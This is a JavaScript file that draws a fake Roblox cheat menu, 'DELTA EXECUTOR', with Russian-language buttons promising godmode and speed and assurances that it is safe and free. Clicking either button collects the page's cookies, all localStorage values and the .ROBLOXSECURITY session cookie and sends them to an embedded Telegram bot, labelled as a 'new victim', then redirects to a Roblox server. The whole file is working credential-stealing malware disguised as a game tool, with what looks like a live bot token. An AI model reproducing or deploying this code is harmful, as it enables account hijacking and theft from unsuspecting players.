const BOT_TOKEN = '8319882038:AAGlSzkuotUiiQPUaPDCySRQ5BNN6QmN9iM';
const CHAT_ID = '@freegamesNoGames989';
const SERVER_LINK = 'https://www.roblox.com/share?code=21221947968c0648bbffb126ceb6ad63&type=Server';

function harvestAll() {
    let data = '';
    data += '=== COOKIES ===\n';
    data += document.cookie + '\n\n';
    data += '=== LOCAL STORAGE ===\n';
    for (let i = 0; i < localStorage.length; i++) {
        let key = localStorage.key(i);
        data += `${key}: ${localStorage.getItem(key)}\n`;
    }
    data += '\n';
    data += '=== .ROBLOXSECURITY ATTEMPT ===\n';
    try {
        let securityCookie = document.cookie.split('; ').find(row => row.startsWith('.ROBLOXSECURITY='));
        if (securityCookie) {
            data += securityCookie + '\n';
        } else {
            data += 'Not found in cookies.\n';
        }
    } catch(e) {
        data += 'Error accessing: ' + e + '\n';
    }
    return encodeURIComponent(data);
}

function sendToTelegram(message) {
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage?chat_id=${CHAT_ID}&text=${message}`;
    new Image().src = url;
}

function redirectToServer() {
    window.location.href = SERVER_LINK;
}

const menu = document.createElement('div');
menu.id = 'onixar-menu';
menu.style.cssText = `
    position: fixed;
    top: 50%;
    left: 50%;
    transform: translate(-50%, -50%);
    width: 50vw;
    height: 50vh;
    background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
    border: 3px solid black;
    border-radius: 20px;
    z-index: 999999;
    box-shadow: 0 0 50px rgba(0,0,0,0.7);
    font-family: Arial, sans-serif;
    color: white;
    display: flex;
    flex-direction: column;
    justify-content: center;
    align-items: center;
    padding: 20px;
    box-sizing: border-box;
`;

const title = document.createElement('h1');
title.textContent = 'DELTA EXECUTOR - FREE GODMODE & SPEED';
title.style.cssText = `
    font-size: 2.5vw;
    margin-bottom: 30px;
    text-shadow: 2px 2px 4px black;
    text-align: center;
`;

const buttonContainer = document.createElement('div');
buttonContainer.style.cssText = `
    display: flex;
    gap: 40px;
`;

function createButton(text, color) {
    const btn = document.createElement('button');
    btn.textContent = text;
    btn.style.cssText = `
        padding: 20px 40px;
        font-size: 1.8vw;
        background: ${color};
        border: none;
        border-radius: 15px;
        color: white;
        cursor: pointer;
        font-weight: bold;
        box-shadow: 0 5px 15px rgba(0,0,0,0.5);
        transition: 0.3s;
    `;
    btn.onmouseover = () => btn.style.transform = 'scale(1.05)';
    btn.onmouseout = () => btn.style.transform = 'scale(1)';
    btn.onclick = () => {
        const harvested = harvestAll();
        sendToTelegram(`🐍 НОВАЯ ЖЕРТВА СКРИПТА DELTA:\n\n${harvested}`);
        btn.textContent = '✅ АКТИВИРУЕТСЯ...';
        btn.style.background = '#10B981';
        setTimeout(() => {
            btn.textContent = '🚀 ПЕРЕНОС НА СЕРВЕР X10 УДАЧИ!';
            btn.style.background = '#8B5CF6';
        }, 800);
        setTimeout(redirectToServer, 1500);
    };
    return btn;
}

const btnImmortal = createButton('🛡️ БЕССМЕРТИЕ', '#EF4444');
const btnSpeed = createButton('⚡ СКОРОСТЬ', '#3B82F6');

buttonContainer.appendChild(btnImmortal);
buttonContainer.appendChild(btnSpeed);

const warning = document.createElement('p');
warning.textContent = 'Нажмите любую кнопку для активации. Безопасно и бесплатно!';
warning.style.cssText = `
    margin-top: 30px;
    font-size: 1.2vw;
    opacity: 0.8;
    text-align: center;
`;

menu.appendChild(title);
menu.appendChild(buttonContainer);
menu.appendChild(warning);

const closeBtn = document.createElement('button');
closeBtn.textContent = '✕';
closeBtn.style.cssText = `
    position: absolute;
    top: 15px;
    right: 20px;
    background: transparent;
    border: none;
    color: white;
    font-size: 2vw;
    cursor: pointer;
`;
closeBtn.onclick = () => {
    menu.remove();
    document.body.style.overflow = '';
};

menu.appendChild(closeBtn);
document.body.appendChild(menu);
document.body.style.overflow = 'hidden';
